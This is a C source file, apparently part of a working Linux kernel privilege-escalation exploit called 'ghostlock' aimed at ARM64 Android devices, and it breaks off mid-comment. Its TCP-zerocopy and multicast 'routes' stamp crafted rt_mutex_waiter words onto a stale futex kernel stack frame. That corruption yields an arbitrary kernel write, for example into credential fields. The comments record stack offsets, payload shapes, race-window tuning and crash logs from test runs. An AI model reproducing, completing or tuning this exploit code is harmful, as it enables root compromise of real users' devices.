#include "common.h"
#include <time.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
static double fops_elapsed_ms(struct timespec *ref) {
  struct timespec now;
  clock_gettime(CLOCK_MONOTONIC, &now);
  return (now.tv_sec - ref->tv_sec) * 1000.0 + (now.tv_nsec - ref->tv_nsec) / 1e6;
}
extern int pselect_custom_write;

int route_last_step;
int route_last_errno;

/* TCP zerocopy route: getsockopt(TCP_ZEROCOPY_RECEIVE) parks a frame whose
 * zc bytes overlay the stale rt_mutex_waiter.  do_tcp_getsockopt keeps
 * "struct tcp_zerocopy_receive zc" in its own stack frame (disasm: the local
 * lives at sp+0x40 of a 0x190 frame), and that address is exactly
 * stale_waiter + 0x08 -- which is what fixes the word mapping:
 *
 *   zc[0x18] -> waiter+0x20 = pi_tree_entry.rb_right
 *   zc[0x20] -> waiter+0x28 = pi_tree_entry.rb_left
 *   zc[0x28] -> waiter+0x30 = task            (upstream: "zc[0x28] is task")
 *   zc[0x30] -> waiter+0x38 = lock            (upstream: "zc[0x30] is lock")
 *   zc[0x38] -> waiter+0x40 = wake_state  ) both must stay in range or
 *   zc[0x3c] -> waiter+0x44 = prio        ) do_tcp_getsockopt returns EINVAL
 *     (0x3f9f44: tst w8,#0xfffffffd on [sp+0x78]; 0x3f9f3c: cbnz [sp+0x7c])
 *
 * Putting lock at zc[0x38] instead -- i.e. assuming zc == waiter+0x00 -- makes
 * the validated word hold a kernel VA and every call returns EINVAL (Root
 * Cause E, the 1920x EINVAL seen earlier).  Deleting the payload words
 * altogether is worse still: waiter->lock stays 0 and the walk does
 * raw_spin_lock(&NULL->wait_lock) -> the observed NULL read panic.
 * This is byte-for-byte the template shipped by upstream main and by the
 * very-not-stable-dev route/tcp_zerocopy_route.cpp. */
#define TCP_PUNCH_SHMEM_LEN (16 * 1024 * 1024)
/* caps a route that never wins so a lost run does not spend the app timeout */
#define TCP_ROUTE_ATTEMPTS 128
/* Upstream's authoritative tuning (app/src/main/assets/kernel_profiles/
 * execution-tcp-zerocopy.conf) is attempts = 2000, arm_sequence = 16,
 * post_receive_hold_iterations = 20000, with the route budgeted at
 * race.route_done_timeout_ms = 300000.  This port only allowed 128 -- and
 * because the consumer is not released until seq >= arm_sequence (16), a
 * short cap can simply run out before a winning iteration.  Default to the
 * upstream count; override with GHOSTLOCK_TCP_ATTEMPTS for quick probes. */
static int tcp_attempts(void) {
  const char *e = getenv("GHOSTLOCK_TCP_ATTEMPTS");
  if (e && *e) {
    int n = atoi(e);
    if (n > 0 && n <= 100000) return n;
  }
  return 2000;
}
#define TCP_ARM_SEQ 16
#define TCP_POST_GETSOCKOPT_HOLD 20000
/* compact pselect retry */
#define PSELECT_CFI_ROUTE_ATTEMPTS 4

struct tcp_punch_state {
  int fd;
  size_t page_size;
};

static atomic_int tcp_punch_go;
static atomic_int tcp_punch_stop;
static atomic_int tcp_punch_phase;
/* errno of the first puncher fallocate that failed; 0 while healthy */
static atomic_int tcp_punch_failed;

static void tcp_wait_for_consumer_idle(int seq) {
  /* Wait (bounded) for the consumer to ACK that it observed this seq and
   * incremented consumer_calls BEFORE we release the flag. The old scheme
   * reset punch_consume_go immediately after a short yield spin; on dace the
   * consumer could never be scheduled inside that window (cores park and it was
   * often co-located with main), so consumer_calls stayed 0. With the ACK the
   * consumer only has to run once -- which it will even on a shared core,
   * because main is yielding here.
   *
   * Window length = 100M spins, upstream's own constant
   * (route/multicast_waiter_route.cpp:77 waits the same 100000000 spins for
   * consumer_calls>0).  Ours was 2M (~4-5 ms), which measured 2026-10-04 as
   * the dominant failure: the consumer is created per route, and 18/18 logged
   * route failures were `done=0 calls=0 step=55` -- it never fired at all,
   * with the win/lose split tracking whether the consumer's startup line
   * preceded the route's ENTER line.  A fresh thread needs tens of ms on a
   * loaded wearable; 4-5 ms only works when the thread happens to be warm. */
  for (int spin = 0; spin < 100000000; spin++) {
    if (atomic_load(&consumer_release_ack) == seq) break;
    __asm__ volatile("yield" ::: "memory");
  }
  atomic_store(&punch_consume_go, 0);
  /* Two conditions, not one.  inflight==0 alone is ambiguous: it is also the
   * value left over from the PREVIOUS seq, so a route thread that spins on
   * inflight can pass this loop before the consumer has even started, and then
   * re-enter the kernel (pr_info/log_sync) in the middle of the walk -- which
   * rewrites the stamp frame with the in-flight syscall's own words and makes
   * the walk fault on a user address.  consumer_done_seq only advances after
   * sched_setattr() has actually returned for this seq, so requiring both
   * makes "the walk is over" unambiguous.  Keep the spin bounded: this thread
   * must never enter the kernel while the stamp is live, and usleep() here
   * would do exactly that. */
  for (long spin = 0; spin < 200000000L; spin++) {
    if (atomic_load(&consumer_inflight) == 0 &&
        atomic_load(&consumer_done_seq) == seq)
      break;
    __asm__ volatile("yield" ::: "memory");
  }
}

static int tcp_make_pair(int *client_fd, int *server_fd) {
  int listener = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (listener < 0) {
    return -1;
  }
  int one = 1;
  setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));

  struct sockaddr_in addr;
  memset(&addr, 0, sizeof(addr));
  addr.sin_family = AF_INET;
  addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
  addr.sin_port = 0;

  if (bind(listener, (struct sockaddr *)&addr, sizeof(addr)) != 0 ||
      listen(listener, 1) != 0) {
    int saved = errno;
    close(listener);
    errno = saved;
    return -1;
  }

  socklen_t addr_len = sizeof(addr);
  if (getsockname(listener, (struct sockaddr *)&addr, &addr_len) != 0) {
    int saved = errno;
    close(listener);
    errno = saved;
    return -1;
  }

  *client_fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (*client_fd < 0) {
    int saved = errno;
    close(listener);
    errno = saved;
    return -1;
  }
  if (connect(*client_fd, (struct sockaddr *)&addr, sizeof(addr)) != 0) {
    int saved = errno;
    close(*client_fd);
    close(listener);
    errno = saved;
    return -1;
  }

  *server_fd = accept4(listener, NULL, NULL, SOCK_CLOEXEC);
  int saved = errno;
  close(listener);
  if (*server_fd < 0) {
    close(*client_fd);
    errno = saved;
    return -1;
  }
  return 0;
}

static void *tcp_punch_thread(void *arg) {
  disable_rseq_for_thread();
  struct tcp_punch_state *state = arg;
  while (!atomic_load(&tcp_punch_go) && !atomic_load(&tcp_punch_stop)) {
    sched_yield();
  }
  while (!atomic_load(&tcp_punch_stop)) {
    if (fallocate(state->fd, 0, 0, TCP_PUNCH_SHMEM_LEN) != 0) {
      atomic_store(&tcp_punch_failed, errno ? errno : EIO);
      pr_warning("tcp punch fill errno=%d\n", errno);
      break;
    }
    atomic_store(&tcp_punch_phase, 1);
    if (fallocate(state->fd, FALLOC_FL_PUNCH_HOLE | FALLOC_FL_KEEP_SIZE,
                  (off_t)state->page_size,
                  TCP_PUNCH_SHMEM_LEN - state->page_size) != 0) {
      /* without the hole the target page keeps stale contents and the
       * zerocopy write misses */
      atomic_store(&tcp_punch_failed, errno ? errno : EIO);
      pr_warning("tcp punch hole errno=%d\n", errno);
    }
    atomic_store(&tcp_punch_phase, 0);
    if (atomic_load(&tcp_punch_failed)) {
      break;
    }
  }
  return NULL;
}

void do_tcp_fake_lock_route(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    route_last_step = 40;
    route_last_errno = 0;
    pr_warning("tcp route missing page=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return;
  }

  int client_fd = -1;
  int server_fd = -1;
  int punch_fd = -1;
  char *map = MAP_FAILED;
  pthread_t puncher;
  int puncher_started = 0;
  int route_ok = 0;

  if (tcp_make_pair(&client_fd, &server_fd) != 0) {
    route_last_step = 41;
    route_last_errno = errno;
    pr_warning("tcp route pair setup failed errno=%d\n", errno);
    return;
  }

  size_t page_size = (size_t)sysconf(_SC_PAGESIZE);
  punch_fd = (int)syscall(SYS_memfd_create, "ghostlock-tcp", MFD_CLOEXEC);
  if (punch_fd < 0 ||
      fallocate(punch_fd, 0, 0, TCP_PUNCH_SHMEM_LEN) != 0) {
    route_last_step = 42;
    route_last_errno = errno;
    pr_warning("tcp route memfd/fallocate errno=%d\n", errno);
    goto out;
  }
  map = mmap(NULL, TCP_PUNCH_SHMEM_LEN, PROT_READ | PROT_WRITE,
             MAP_SHARED, punch_fd, 0);
  if (map == MAP_FAILED) {
    route_last_step = 43;
    route_last_errno = errno;
    pr_warning("tcp route mmap errno=%d\n", errno);
    goto out;
  }
  for (size_t off = 0; off < TCP_PUNCH_SHMEM_LEN; off += page_size) {
    map[off] = 0x55;
  }

  struct tcp_punch_state state = {.fd = punch_fd, .page_size = page_size};
  /* clear before the thread can start */
  atomic_store(&tcp_punch_stop, 0);
  atomic_store(&tcp_punch_phase, 0);
  atomic_store(&tcp_punch_failed, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&punch_consume_go, 0);
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  if (pthread_create(&puncher, NULL, tcp_punch_thread, &state) != 0) {
    route_last_step = 44;
    route_last_errno = errno;
    pr_warning("tcp route punch thread errno=%d\n", errno);
    goto out;
  }
  puncher_started = 1;

  /* waiter->task carries init_task's phys alias, not the image address */
  uintptr_t waiter_task = SLIDE_INIT_TASK;
  int arm_seq = TCP_ARM_SEQ;
  int post_hold = TCP_POST_GETSOCKOPT_HOLD;

  pr_info("tcp route enter page=%016zx fake_lock=%016zx fake_w0=%016zx "
          "fake_task=%016zx task=%016zx attempts=%d arm=%d hold=%d\n",
          page_base, fake_lock, fake_w0, fake_task, waiter_task,
          tcp_attempts(), arm_seq, post_hold);

  atomic_store(&tcp_punch_go, 1);
  /* custom-write mode: fire the PI walk immediately */
  atomic_store(&main_route_delay_usec, 0);

  char sendbuf[64];
  memset(sendbuf, 0x33, sizeof(sendbuf));

  int attempts = tcp_attempts();
  for (int i = 1; i <= attempts && !route_ok; i++) {
    int calls_before = atomic_load(&consumer_calls);
    int success_before = atomic_load(&consumer_success);
    if (i <= 40 || (i % 200) == 0)
      pr_info("route seq=%d pre-send phase=%d\n", i,
              atomic_load(&tcp_punch_phase));
    (void)send(server_fd, sendbuf, sizeof(sendbuf), MSG_DONTWAIT);
    while (atomic_load(&tcp_punch_phase)) {
      sched_yield();
    }
    if (i <= 40)
      pr_info("route seq=%d post-send phase=%d\n", i,
              atomic_load(&tcp_punch_phase));
    for (int spin = 0;
         !atomic_load(&tcp_punch_phase) && !atomic_load(&tcp_punch_failed) &&
         spin < 10000000;
         spin++) {
      __asm__ volatile("yield" ::: "memory");
    }
    if (atomic_load(&tcp_punch_failed)) {
      route_last_step = 46;
      route_last_errno = atomic_load(&tcp_punch_failed);
      pr_warning("tcp route puncher failed errno=%d\n", route_last_errno);
      break;
    }

    unsigned char zc[0x40];
    memset(zc, 0, sizeof(zc));
    /* zc == stale waiter + 0x08, so 0x18/0x20 are the pi_tree child slots and
     * 0x28/0x30 land on task/lock.  address (0x00) and length (0x08) stay 0:
     * the copybuf pair below is what drives the copy, and a non-zero address
     * would make tcp_zerocopy_receive try to remap skb pages instead of just
     * parking the frame.  zc[0x38] and zc[0x3c] stay 0 for the EINVAL guard. */
    put64(zc, 0x18, (uint64_t)(uintptr_t)(map + page_size));
    put32(zc, 0x20, sizeof(sendbuf));
    put64(zc, 0x28, waiter_task);
    put64(zc, 0x30, fake_lock);

    socklen_t len = sizeof(zc);
    errno = 0;
    int ret = getsockopt(client_fd, IPPROTO_TCP, TCP_ZEROCOPY_RECEIVE, zc,
                         &len);
    int saved_errno = errno;
    if (i <= 40)
      pr_info("route seq=%d zc ret=%d errno=%d len=%u\n", i, ret,
              saved_errno, (unsigned)len);
    /* release the consumer only once the zerocopy write landed in the
     * waiter frame; earlier release walks a half-written waiter */
    if (i >= arm_seq && ret == 0) {
      atomic_store(&punch_consume_go, i);
      if (i <= 40)
        pr_info("route seq=%d released consumer\n", i);
      for (int spin = 0; spin < post_hold; spin++) {
        __asm__ volatile("yield" ::: "memory");
      }
      tcp_wait_for_consumer_idle(i);
      if (i <= 40)
        pr_info("route seq=%d consumer idle\n", i);
    }

    int calls = atomic_load(&consumer_calls);
    int success = atomic_load(&consumer_success);
    if (calls <= calls_before || success <= success_before) {
      if ((i % 100) == 0 || ret != 0) {
        pr_info("tcp route seq=%d ret=%d errno=%d len=%u calls=%d "
                "success=%d\n",
                i, ret, saved_errno, len, calls, success);
      }
      continue;
    }
    /* consumer fired: the PI walk derefed the crafted waiter and wrote.
     * stages verify their own effects; no cfi stage here. */
    pr_info("tcp route won seq=%d\n", i);
    route_ok = 1;
    route_last_step = 0;
    route_last_errno = 0;
  }

out:
  atomic_store(&punch_consume_go, 0);
  atomic_store(&punch_consume_stop, 1);
  atomic_store(&tcp_punch_go, 0);
  atomic_store(&tcp_punch_stop, 1);
  if (puncher_started) {
    pthread_join(puncher, NULL);
  }
  if (map != MAP_FAILED) {
    munmap(map, TCP_PUNCH_SHMEM_LEN);
  }
  if (punch_fd >= 0) {
    close(punch_fd);
  }
  if (server_fd >= 0) {
    close(server_fd);
  }
  if (client_fd >= 0) {
    close(client_fd);
  }
  if (!route_ok && route_last_step == 0) {
    route_last_step = 45;
  }
  pr_info("tcp route done=%d calls=%d success=%d step=%d errno=%d\n",
          route_ok, atomic_load(&consumer_calls),
          atomic_load(&consumer_success), route_last_step,
          route_last_errno);
}

/* ---------------------------------------------------------------------
 * Multicast-waiter route -- the 5.x W1/W2 carrier.
 *
 * Upstream (very-not-stable-dev src/core/route/multicast_waiter_route.cpp and
 * the one-shot do_kernel5_fake_lock_route) uses this for "older kernels / 5.15".
 * setsockopt(IPPROTO_IP, MCAST_BLOCK_SOURCE) makes ip_setsockopt() do
 *     copy_from_user(&greqs, optval, sizeof(greqs))     -- 0x108 bytes
 * into a `struct group_source_req` local in its own stack frame.  Because the
 * call is issued by the *same* thread that has just returned from
 * FUTEX_WAIT_REQUEUE_PI, that local overlaps the stale rt_mutex_waiter left on
 * this thread kernel stack.
 *
 * Geometry for this image (see the offsets.h entry for the derivation):
 *   setsockopt chain  __arm64_sys_setsockopt 0x10 + __sys_setsockopt 0x80 +
 *                     sock_common_setsockopt 0x40 + udp_setsockopt 0x10 +
 *                     ip_setsockopt (stp -0x60 + sub 0x230) 0x290, greqs@+0x18
 *                     => greqs = sp0 - 0x358
 *   futex chain       __arm64_sys_futex 0xa0 + do_futex 0x140 +
 *                     futex_wait_requeue_pi 0x1b0, rt_waiter@sp+0x98
 *                     => rt_waiter = sp0 - 0x2f8
 *   => off = waiter - greqs = 0x358 - 0x2f8 = 0x60
 *      buffer[off + F] <-> waiter + F   (both sp0 are the same entry frame, so
 *      pt_regs / Ein cancel out of the difference).
 *   Independent cross-checks: upstream's own 5.15.189 profile ships
 *   waiter_off = 96, and the r42 Oops put the stale rt_waiter at stack depth
 *   0x4e8 = Ein(0x1f0) + 0x2f8, exactly as predicted.
 *
 * So unlike the tcp/pselect carriers the 264-byte multicast stamp covers the
 * whole rt_mutex_waiter (tree_entry, pi_tree_entry, task, lock).
 *
 * THE WINDOW IS THE WHOLE TRICK.  The stamp only survives if this thread does
 * not re-enter the kernel before the consumer's PI walk reads it, because the
 * bytes live in *this* thread's dead futex frame at absolute stack depth
 * [Ein+0x250, Ein+0x358].  fsync()/write() go through f2fs and reach far below
 * that, silently rewriting waiter+0x38 with stale filesystem pointers -- which
 * is exactly what the earlier rounds observed there.  Upstream only ever calls
 * sched_yield() (shallow, ~0x2d0 total) in this window; we use a bare `yield`
 * instruction and no kernel entry at all.
 *
 * Payload shape is byte-for-byte upstream's: a RED tree_entry node whose
 * parent is target-8, so rb_erase_cached() goes straight to
 * __rb_change_child(node, child = value, parent = target-8) and writes
 * ((rb_node *)(target-8))->rb_right, i.e. *(target) := value.
 */
#ifndef MCAST_BLOCK_SOURCE
#define MCAST_BLOCK_SOURCE 43
#endif
#define MCAST_STAMP_LEN 264
/* ONE WALK PER LOCK (gl180).
 *
 * A walk is DESTRUCTIVE to the lock it lands on: rt_mutex_adjust_prio_chain
 * enqueues our stamp waiter into lock->waiters (rewriting rb_node and
 * rb_leftmost), so a SECOND walk on the same lock reads an rb_leftmost that
 * points at the PREVIOUS walk's waiter -- a node that is neither ours nor a
 * member of that lock -- and rt_mutex_top_waiter() fires its
 * BUG_ON(w->lock != lock) at kernel/locking/rtmutex_common.h:118.  That is
 * exactly the crash the 19:55 (gl179) ignition produced: x27 = slab_base+0xe80
 * (this stage's own fake lock) and x0 = a kernel-stack waiter.  The same read
 * also produces the +0x4b8 faults when the waiter it lands on is a stale
 * mm_struct field instead.
 *
 * The port already wrote this rule down at util.c:1551 ("a second pass over the
 * same lock trips rt_mutex_top_waiter() BUG_ON (observed: rtmutex_common.h:118,
 * Comm: gl87)") and honoured it for the two-slot page -- but this 8-attempt
 * loop was the one place that ignored it, re-firing at the SAME slot up to 8
 * times.  Measured 2026-10-03 20:05: every mcast panic this session happened
 * inside that loop.
 *
 * So the default is exactly ONE walk per page/slot.  A miss is now handled one
 * level up, where it is safe: retry_write_stage() -> do_one_write() ->
 * prepare_good_kernel_page() returns a FRESH page with FRESH owners
 * (util.c:277), i.e. a genuinely different lock.  GHOSTLOCK_MCAST_ATTEMPTS
 * re-arms the old same-lock retry for A/B only -- do not ship >1. */
#define MCAST_ROUTE_ATTEMPTS_MAX 8
/* Default 3, not 1.
 *
 * gl180 set this to 1 to stop re-walking the SAME lock (a walk dirties it, and
 * the second walk then follows the first one's stale links).  But the retry
 * loop only iterates while `route_ok == 0`, and route_ok is set the moment the
 * consumer FIRED -- so a retry can only ever happen when calls==0, i.e. when no
 * walk happened at all and the lock is still clean.  With 1, a single missed
 * consumer window (the 4-5 ms ACK wait) ended the whole write and paid a fresh
 * spray (~3 s) for it; with 3, the SAME (now warm) consumer gets two more
 * chances at no correctness cost. */
#define MCAST_ROUTE_ATTEMPTS_DEFAULT 3
static int mcast_route_attempts(void) {
  const char *s = getenv("GHOSTLOCK_MCAST_ATTEMPTS");
  if (s && *s) {
    char *end = NULL;
    long v = strtol(s, &end, 0);
    if (end != s && !*end && v >= 1 && v <= MCAST_ROUTE_ATTEMPTS_MAX)
      return (int)v;
  }
  return MCAST_ROUTE_ATTEMPTS_DEFAULT;
}
/* Monotonic count of walks actually issued, so the log can show whether a run
 * ever walked one lock twice -- the failure mode above.  Printed per route. */
static unsigned g_mcast_walk_seq;
/* Total re-stamps issued, so a run can report how much stamp-refreshing the
 * window actually needed (see MCAST_RESTAMP). */
static long mcast_restamps;
#define MCAST_ARM_SEQ 1
/* Pure user-space yield count between the stamping setsockopt and the next
 * kernel entry on the waiter thread.  The walk needs a window and that window
 * must contain NO kernel entry at all (see the long comment at the top of the
 * route).  ~100M `yield` instructions is a couple of hundred ms on this part,
 * orders of magnitude more than the consumer needs to notice the flag. */
#define MCAST_POST_SETSOCKOPT_HOLD 2000L

/* --- STAMP FRESHNESS (2026-10-08) -------------------------------------------
 * MCAST RESTAMP.  The stamp is 264 bytes written into THIS thread's dead
 * futex_wait_requeue_pi frame at absolute stack depth [Ein+0x250, Ein+0x358],
 * and the consumer reads it from another core.  "The window is the whole trick"
 * (above) was read as "keep the thread out of the kernel", which is necessary
 * but NOT sufficient: the frame is also clobbered by anything the kernel runs
 * on this thread while it is parked, which at AFU is dominated by **the timer
 * tick preempting a spinning thread** -- the scheduler's own frames reach below
 * Ein+0x358.  A quiet BFU machine never preempts the spinner, which is why this
 * port works there and never at AFU.
 *
 * Measured signature (this is what the +0x4b8 at AFU is; identical to the
 * 2026-10-03 record quoted in main.c next to consumer_inflight):
 *     Unable to handle kernel read ... at virtual address 0000007fc2297028
 *     pc : rt_mutex_adjust_prio_chain+0x4b8   x0 : 0000007fc2296ff0
 *     x27 : ffffff8034024e80  (= our fake_lock, page + LOCK_OFF)
 * x27 proves the stamp's `lock` word was still ours, but the word the walk
 * loaded out of [x27+0x10] is a USER address ending in ...ff0 -- the
 * userspace stack slot, i.e. the in-flight syscall's own buffer pointer.
 * At AFU 12 of 16 attempts ended exactly here; at BFU it is rare.
 *
 * FIX: stop trying to keep the stamp from ageing and instead never let it age.
 * The stamping setsockopt() is IDEMPOTENT -- it writes the same 264 bytes at
 * the same stack slot and does not touch that slot again on the way out -- so
 * re-issuing it in a tight loop bounds the stamp's age to one round no matter
 * how long the consumer takes to reach its walk, or how often this thread is
 * preempted in between (a preemption is now harmless: the next round rewrites
 * the frame before the walk can read it).
 *
 * The loop runs until consumer_done_seq reaches this seq, i.e. until the walk
 * has actually returned -- not merely until the ack, which is published BEFORE
 * the sched_setattr() -- and it clears punch_consume_go at the instant the ack
 * appears, exactly as tcp_wait_for_consumer_idle() used to, so this is still
 * exactly one walk per lock (the rule at "ONE WALK PER LOCK").
 *
 * GHOSTLOCK_MCAST_RESTAMP=0 restores the old single-stamp + fixed-spin
 * behaviour, for A/B only.  Any other value is the round count. */
#define MCAST_RESTAMP_SPIN 2000L
#define MCAST_RESTAMP_ROUNDS_DEFAULT 50000L
#define MCAST_RESTAMP_ROUNDS_MAX 4000000L
static long mcast_restamp_rounds(void) {
  const char *s = getenv("GHOSTLOCK_MCAST_RESTAMP");
  if (!s || !*s) return MCAST_RESTAMP_ROUNDS_DEFAULT;
  char *end = NULL;
  long v = strtol(s, &end, 0);
  if (end == s || *end || v < 0) return MCAST_RESTAMP_ROUNDS_DEFAULT;
  if (v == 0) return 0;                       /* off: the old window */
  if (v > MCAST_RESTAMP_ROUNDS_MAX) v = MCAST_RESTAMP_ROUNDS_MAX;
  return v;
}

void do_multicast_fake_lock_route(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    route_last_step = 50;
    route_last_errno = 0;
    pr_warning("mcast route missing page=%016zx lock=%016zx fops=%016zx\n",
               page_base, fake_lock, fake_fops);
    return;
  }

  int fd = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
  if (fd < 0) {
    route_last_step = 51;
    route_last_errno = errno;
    pr_warning("mcast route socket errno=%d\n", errno);
    return;
  }

  unsigned off = multicast_waiter_off();
  /* Which waiter field holds the crafted node matters.  Upstream's
   * encode_compact_waiter() for the preserve-child (W2) case writes
   *     waiter+0x18 = pc
   *     waiter+0x20 = rb_right
   *     waiter+0x28 = rb_left
   * while this port writes the same triple at waiter+0x00/0x08/0x10, i.e.
   * into `tree_entry` instead of `pi_tree_entry`.  The PI walk erases
   * pi_tree_entry, so the placement is selectable here:
   *     GHOSTLOCK_MCAST_TRIPLE_OFF=0x18   (upstream placement)
   *     GHOSTLOCK_MCAST_TRIPLE_OFF=0      (this port's original placement)
   * 0x30/0x38 (task/lock) stay put in both cases -- they match the official
   * 5.15 profile (task_offset=48, lock_offset=56, waiter_off=96). */
  unsigned tri = 0;
  const char *tri_env = getenv("GHOSTLOCK_MCAST_TRIPLE_OFF");
  if (tri_env && *tri_env) {
    long v = strtol(tri_env, NULL, 0);
    if (v >= 0 && v <= 0x28) tri = (unsigned)v;
  }
  const char *probe_env = getenv("GHOSTLOCK_MCAST_PROBE");
  int mcast_probe = probe_env && *probe_env ? (int)strtol(probe_env, NULL, 0) : 0;
  /* tree_entry relink, byte-for-byte the upstream shape: pc = target-8 (RED),
   * right = value, left = 0 -> __rb_change_child() stores `value` into
   * ((rb_node*)pc)->rb_right, which is exactly target, so *(target) = value. */
  /* Two node shapes are possible, and they are NOT equivalent:
   *
   *  shape A (default, the mcast patch's original):
   *      { pc = (target-8)&~3, rb_right = value, rb_left = 0 }
   *    rb_left == 0 makes rb_erase() take arm A, whose primary store is the
   *    *conditional* one in __rb_change_child():
   *        if (*(target+8) == node)  *(target+8) = value;
   *        else                      *(target)   = value;
   *    -> whether the write lands on `target` at all depends on the 8 bytes
   *       that happen to sit at target+8.  +0x7A8 (comm) worked because
   *       comm[8..15] is ASCII; +0x798 (cred) does not, because *(0x7A0)
   *       (cached_requested_key) does not look like our node.
   *
   *  shape B (what the payload printer itself calls "[upstream shape]"):
   *      { pc = value, rb_right = 0, rb_left = target }
   *    rb_right == 0 makes rb_erase() take arm B, where the primary store is
   *    UNCONDITIONAL:
   *        *(node->rb_left) = node->__rb_parent_color;
   *    i.e.  *(target) = value, always, for any target.
   *
   * GHOSTLOCK_MCAST_SHAPE=b selects shape B. */
  const char *shape_env = getenv("GHOSTLOCK_MCAST_SHAPE");
  int shape_b = shape_env && (*shape_env == 'b' || *shape_env == 'B');
  uint64_t tree_pc = shape_b ? (uint64_t)(fake_right ? fake_right : 0)
                             : (((uint64_t)pselect_custom_target - 8) & ~(uint64_t)3);
  uint64_t tree_right = shape_b ? 0 : (fake_right ? (uint64_t)fake_right : 0);
  uint64_t tree_left = shape_b ? (uint64_t)pselect_custom_target : 0;

  atomic_store(&punch_consume_go, 0);
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&main_route_delay_usec, 0);

  int walk_id = (int)++g_mcast_walk_seq;
  int attempts = mcast_route_attempts();
  long restamp_rounds = mcast_restamp_rounds();
  long restamp_base = mcast_restamps;
  /* restamp= is reported HERE, before the stamp, on purpose.
   *
   * The arm-verification criterion for GHOSTLOCK_MCAST_RESTAMP used to be the
   * restamps= field of "mcast route done=..." -- but that line only prints when
   * the route COMPLETES, and a route that dies inside the PI walk never gets
   * there.  Measured 2026-10-08: three archived attempts, zero "restamps="
   * lines, i.e. the arm could not be verified on exactly the attempts that
   * matter.  Anything an archive must be able to read has to be printed before
   * the stamp. */
  pr_info("mcast route enter walk#%d self=%d cpu=%d waiter_tid=%d page=%016zx "
          "lock=%016zx task=%016zx target=%016zx value=%016zx off=%u "
          "attempts=%d probe=%d restamp=%ld\n",
          walk_id, (int)syscall(SYS_gettid), sched_getcpu(),
          atomic_load(&waiter_tid), page_base, fake_lock, fake_task,
          pselect_custom_target, tree_right, off, attempts,
          mcast_probe, restamp_rounds);
  /* The waiter's lock/task words go into the stamp too, and a crash at
   * rt_mutex_adjust_prio_chain+0x1b0 (ldar w8,[x27] with x27==0) means the walk
   * read `waiter->lock == 0`.  Printing what we actually handed the kernel is
   * the only way to tell "we stamped a zero" from "the stamp was rewritten after
   * we wrote it" -- both were live hypotheses on 2026-10-04 22:06, where the
   * crashing thread was the W2 second shot's consumer (same page, slot 1). */
  pr_info("mcast shape=%c tri=%u pc=%016zx right=%016zx left=%016zx "
          "lock=%016zx task=%016zx\n",
          shape_b ? 'B' : 'A', tri, tree_pc, tree_right, tree_left,
          (uintptr_t)fake_lock, (uintptr_t)fake_task);
  log_sync();

  int route_ok = 0;
  int prev_ret = 0;
  int prev_errno = 0;
  for (int i = 1; i <= attempts && !route_ok; i++) {
    int calls_before = atomic_load(&consumer_calls);
    int success_before = atomic_load(&consumer_success);

    unsigned char stamp[MCAST_STAMP_LEN];
    memset(stamp, 0, sizeof(stamp));
    /* Calibration probe (GHOSTLOCK_MCAST_PROBE=1): every qword becomes its own
     * canonical, unmapped *user* address
     *     marker(k) = 0x00000000DEAD0000 | k            (k = qword index)
     * The walk dereferences whatever waiter field it reaches first, faults on
     * the marker, and the Oops prints it verbatim, so
     *     k = fault & 0xffff  ->  buffer_offset = 8*k  ->  off = 8*k - field
     * -- no pt_regs, no Ein, no frame-length arithmetic at all.  (The previous
     * `(i>>3)<<12` encoding overlapped the 0xDEAD0000 tag and was therefore
     * undecodable; keep the tag in bits 16..31 and the index in bits 0..7.) */
    if (mcast_probe) {
      for (unsigned i = 0; i + 8 <= sizeof(stamp); i += 8)
        put64(stamp, i, 0xDEAD0000ULL | (uint64_t)(i >> 3));
    } else {
      /* Byte-for-byte upstream's shape (devref payload_builder.cpp
       * encode_multicast_waiter + multicast_waiter_stamp):
       *   waiter+0x00 = (target - 8) & ~3   RED, so ____rb_erase_color never
       *                                     runs and rb_erase_cached() falls
       *                                     straight into __rb_change_child()
       *   waiter+0x08 = value               the child that gets hooked in
       *   waiter+0x10..0x2f = 0
       *   waiter+0x30 = fake_task
       *   waiter+0x38 = fake_lock */
      /* GHOSTLOCK_MCAST_STAMP=port restores this port's original behaviour
       * (a node triple written into the stamp).  UPSTREAM DOES NOT DO THIS.
       * route/multicast_waiter_route.cpp only calls encode_multicast_waiter(),
       * which writes exactly two words -- waiter+task_offset and
       * waiter+lock_offset -- and then overwrites stamp+8 with AF_UNSPEC.  The
       * crafted rb_node is NOT in the stamp: it lives in the payload page
       * (payload_builder writes {pc=value,right=0,left=target} there), and the
       * walk reaches it through lock->waiters.rb_leftmost, which is also page
       * content.  Writing a triple here instead clobbers 24 bytes upstream
       * deliberately leaves zero -- and only "works" by accident when the
       * conditional branch of __rb_change_child() happens to pick the target. */
      /* DEFAULT = this port's triple (measured: removing it makes W1 oops, so
       * on this device's page layout the stamp really does carry the node).
       * GHOSTLOCK_MCAST_STAMP=upstream selects upstream's variant, which writes
       * only task/lock -- kept for A/B, NOT for use. */
      const char *stamp_env = getenv("GHOSTLOCK_MCAST_STAMP");
      int stamp_port = !(stamp_env && (*stamp_env == 'u' || *stamp_env == 'U'));
      if (stamp_port) {
        put64(stamp, off + tri + 0x00, tree_pc);
        put64(stamp, off + tri + 0x08, tree_right);
        if (shape_b) put64(stamp, off + tri + 0x10, tree_left);
      } else {
        uint16_t unspec = 0; /* AF_UNSPEC */
        memcpy(stamp + 8, &unspec, sizeof(unspec));
      }
      put64(stamp, off + 0x30, (uint64_t)fake_task);
      put64(stamp, off + 0x38, (uint64_t)fake_lock);
    }

    /* Every kernel entry on this thread has to happen BEFORE the stamp.  Once
     * setsockopt() returns, the 264 stamped bytes sit in the dead
     * futex_wait_requeue_pi frame at absolute stack depth
     * [Ein+0x250, Ein+0x358] and the consumer's PI walk reads waiter+0x38 out
     * of it from another core.  Any *deep* syscall issued here rewrites that
     * region -- write()/fsync() especially, the f2fs writeback path reaches far
